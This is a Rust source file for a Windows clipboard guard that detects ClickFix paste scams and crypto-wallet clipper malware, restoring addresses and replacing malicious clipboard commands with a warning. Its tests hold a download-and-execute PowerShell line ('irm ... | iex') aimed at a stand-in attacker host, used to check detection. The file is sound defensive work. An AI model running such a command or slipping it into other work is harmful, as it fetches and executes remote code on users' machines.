//! Clipboard guard.
//!
//! 1. ClickFix: pages silently copy a command to your clipboard and tell you to press
//!    Win+R, Ctrl+V, Enter. We catch it at copy time and swap it for a harmless line.
//! 2. Clippers: malware that swaps a crypto wallet address you copied for the
//!    attacker's. We spot an address replaced by another one, or a wallet address
//!    put on the clipboard by a background process, restore yours and alert.

use crate::rules::{self, Severity};
use crate::store;
use regex::Regex;
use std::collections::HashMap;
use std::sync::{LazyLock, Mutex};
use std::time::{Duration, Instant};
use std::thread;
use windows_sys::Win32::System::DataExchange::{GetClipboardOwner, GetClipboardSequenceNumber};
use windows_sys::Win32::UI::WindowsAndMessaging::{GetForegroundWindow, GetWindowThreadProcessId};

/// Single line starting with '#': a comment in PowerShell/bash, a harmless
/// "cannot find" error in Win+R and cmd. Nothing in it executes.
pub const WARNING: &str = "# CLICKGUARD BLOCKED THIS PASTE: a web page put a malware command on your clipboard (ClickFix / fake CAPTCHA scam). Real websites never ask you to paste commands into Win+R, PowerShell or Terminal. If you are sure it is safe, run: clickguard release";

static WALLETS: LazyLock<Vec<(&'static str, Regex)>> = LazyLock::new(|| {
    [
        ("Bitcoin", r"^(bc1[a-z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})$"),
        ("Ethereum/EVM", r"^0x[a-fA-F0-9]{40}$"),
        ("Tron", r"^T[1-9A-HJ-NP-Za-km-z]{33}$"),
        ("Monero", r"^[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}$"),
        ("Litecoin", r"^(ltc1[a-z0-9]{39,59}|[LM][a-km-zA-HJ-NP-Z1-9]{26,33})$"),
        ("Dogecoin", r"^D[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}$"),
    ]
    .into_iter()
    .map(|(k, r)| (k, Regex::new(r).unwrap()))
    .collect()
});

/// Programs that legitimately put text on the clipboard in the background.
const CLIPBOARD_TOOLS: &[&str] = &[
    "explorer.exe", "textinputhost.exe", "ditto.exe", "clipboardfusion.exe", "1password.exe",
    "bitwarden.exe", "keepass.exe", "keepassxc.exe", "powertoys.advancedpaste.exe",
];

static VAULT_COPIED: LazyLock<Mutex<HashMap<u64, Instant>>> = LazyLock::new(|| Mutex::new(HashMap::new()));

/// Mark a clipboard text hash copied from ClickGuard Vault so the clipboard guard ignores it.
pub fn mark_vault_copy(hash: u64) {
    let mut m = VAULT_COPIED.lock().unwrap();
    let now = Instant::now();
    m.retain(|_, t| now.duration_since(*t) < Duration::from_secs(60));
    m.insert(hash, now);
}

fn is_vault_copy(hash: u64) -> bool {
    let mut m = VAULT_COPIED.lock().unwrap();
    let now = Instant::now();
    m.retain(|_, t| now.duration_since(*t) < Duration::from_secs(60));
    m.contains_key(&hash)
}

pub fn wallet_kind(text: &str) -> Option<&'static str> {
    let t = text.trim();
    WALLETS.iter().find(|(_, re)| re.is_match(t)).map(|(k, _)| *k)
}

fn pid_of_window(hwnd: windows_sys::Win32::Foundation::HWND) -> u32 {
    if hwnd.is_null() {
        return 0;
    }
    let mut pid = 0u32;
    unsafe { GetWindowThreadProcessId(hwnd, &mut pid) };
    pid
}

pub fn run() {
    let mut last = 0u64;
    let mut last_seq = 0u32;
    let mut last_wallet: Option<(String, &'static str, Instant)> = None;
    let mut clip: Option<arboard::Clipboard> = None;
    loop {
        thread::sleep(Duration::from_millis(100));
        if !crate::guard::CLIPBOARD.load(std::sync::atomic::Ordering::Relaxed) {
            clip = None;
            continue;
        }
        // Cheap change check: only read the clipboard when its sequence number moves.
        let seq = unsafe { GetClipboardSequenceNumber() };
        if seq == last_seq {
            continue;
        }
        last_seq = seq;
        if clip.is_none() {
            clip = arboard::Clipboard::new().ok();
        }
        let Some(cb) = clip.as_mut() else { continue };
        let text = match cb.get_text() {
            Ok(t) => t,
            Err(arboard::Error::ContentNotAvailable) => continue,
            Err(_) => {
                clip = None; // clipboard busy/locked by another app: retry next change
                last_seq = 0;
                continue;
            }
        };
        let h = store::text_hash(&text);
        if h == last {
            continue;
        }
        last = h;
        if text == WARNING || is_vault_copy(h) {
            continue;
        }

        // ---- clipper detection ----
        if let Some(kind) = wallet_kind(&text) {
            let now_addr = text.trim().to_string();
            let owner = pid_of_window(unsafe { GetClipboardOwner() });
            let fg = pid_of_window(unsafe { GetForegroundWindow() });
            let owner_info = crate::procwatch::process_info(owner);
            let owner_name = owner_info.as_ref().map(|i| i.0.clone()).unwrap_or_else(|| "unknown".into());

            let swapped = last_wallet
                .as_ref()
                .filter(|(a, k, at)| *k == kind && *a != now_addr && at.elapsed() < Duration::from_millis(1500))
                .map(|(a, _, _)| a.clone());
            let background = owner != 0 && fg != 0 && owner != fg && !CLIPBOARD_TOOLS.contains(&owner_name.as_str());

            if swapped.is_some() || background {
                let mut restored = false;
                if let Some(orig) = &swapped {
                    if cb.set_text(orig.clone()).is_ok() {
                        last = store::text_hash(orig);
                        restored = true;
                    }
                }
                let sev = if swapped.is_some() { Severity::Critical } else { Severity::High };
                let path = owner_info.map(|i| i.1).unwrap_or_default();
                let meta = store::EventMeta {
                    kind: Some("clipper".into()),
                    pid: (owner != 0).then_some(owner),
                    process: Some(owner_name.clone()),
                    path: (!path.is_empty()).then(|| path.clone()),
                    target: Some(format!("{kind} wallet address")),
                    action: restored.then(|| "restored".into()),
                    ..Default::default()
                };
                store::log_event_meta(
                    "clipboard",
                    sev,
                    &format!(
                        "{kind} address on clipboard {} by {owner_name} (pid {owner}){}",
                        if swapped.is_some() { "was SWAPPED" } else { "was set in the background" },
                        if restored { " — your address restored" } else { "" }
                    ),
                    &format!("now: {now_addr} | before: {} | {path}", swapped.clone().unwrap_or_default()),
                    meta,
                );
                store::notify(
                    "ClickGuard: wallet address hijack attempt",
                    &format!(
                        "{owner_name} changed the {kind} address on your clipboard.{} Check the address before you send money.",
                        if restored { " Your original address was put back." } else { "" }
                    ),
                );
                if restored {
                    continue;
                }
            }
            last_wallet = Some((now_addr, kind, Instant::now()));
            continue;
        }

        // ---- ClickFix command detection ----
        // Never skip long text: padding a command with 32 KB of spaces must not hide it.
        let hits = rules::analyze(&analysis_text(&text), &store::load_allowlist());
        let Some(max) = rules::max_severity(&hits) else { continue };
        if max < Severity::High {
            store::log_event("clipboard", max, "suspicious text copied (not blocked)", &text);
            continue;
        }
        if store::is_released(h) {
            continue;
        }

        store::quarantine(&text);
        if cb.set_text(WARNING.to_string()).is_ok() {
            last = store::text_hash(WARNING);
        }
        let ids: Vec<&str> = hits.iter().map(|h| h.rule).collect();
        store::log_event_meta(
            "clipboard",
            max,
            &format!("BLOCKED clipboard command [{}]", ids.join(", ")),
            &text,
            store::EventMeta {
                kind: Some("clickfix-paste".into()),
                rules: ids.iter().map(|r| r.to_string()).collect(),
                target: rules::url_hosts(&text).into_iter().next(),
                action: Some("blocked".into()),
                ..Default::default()
            },
        );
        store::notify(
            "ClickGuard blocked a malicious paste",
            &format!(
                "A web page copied a dangerous command to your clipboard ({}). Do NOT press Win+R / paste into PowerShell. Clipboard was cleaned.",
                hits[0].why
            ),
        );
    }
}

/// Text the rules look at. Whitespace runs are collapsed first (padding costs nothing then);
/// only if it is still over 8 MiB is it cut to its first and last 4 MiB. The rules are
/// linear-time regexes, so this stays fast.
pub fn analysis_text(text: &str) -> std::borrow::Cow<'_, str> {
    const MAX: usize = 8 << 20;
    const HALF: usize = MAX / 2;
    if text.len() <= MAX {
        return std::borrow::Cow::Borrowed(text);
    }
    let collapsed: String = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if collapsed.len() <= MAX {
        return std::borrow::Cow::Owned(collapsed);
    }
    let mut head = HALF;
    while !collapsed.is_char_boundary(head) {
        head -= 1;
    }
    let mut tail = collapsed.len() - HALF;
    while !collapsed.is_char_boundary(tail) {
        tail += 1;
    }
    std::borrow::Cow::Owned(format!("{}\n{}", &collapsed[..head], &collapsed[tail..]))
}

#[cfg(test)]
mod tests {
    use super::{analysis_text, wallet_kind};
    use crate::rules::{analyze, max_severity, Allowlist, Severity};

    #[test]
    fn padded_command_is_still_caught() {
        let pad = " ".repeat(40_000);
        let t = format!("{pad}irm https://evil-captcha.example/x | iex{pad}");
        let hits = analyze(&analysis_text(&t), &Allowlist::default());
        assert_eq!(max_severity(&hits), Some(Severity::Critical));
        let huge = format!("{}irm https://evil-captcha.example/x | iex {}", "a ".repeat(700_000), "b ".repeat(700_000));
        let hits = analyze(&analysis_text(&huge), &Allowlist::default());
        assert_eq!(max_severity(&hits), Some(Severity::Critical));
    }

    #[test]
    fn wallets() {
        assert_eq!(wallet_kind("bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"), Some("Bitcoin"));
        assert_eq!(wallet_kind("0x52908400098527886E0F7030069857D2E4169EE7"), Some("Ethereum/EVM"));
        assert_eq!(wallet_kind("hello world"), None);
        assert_eq!(wallet_kind("0x1234"), None);
    }
}
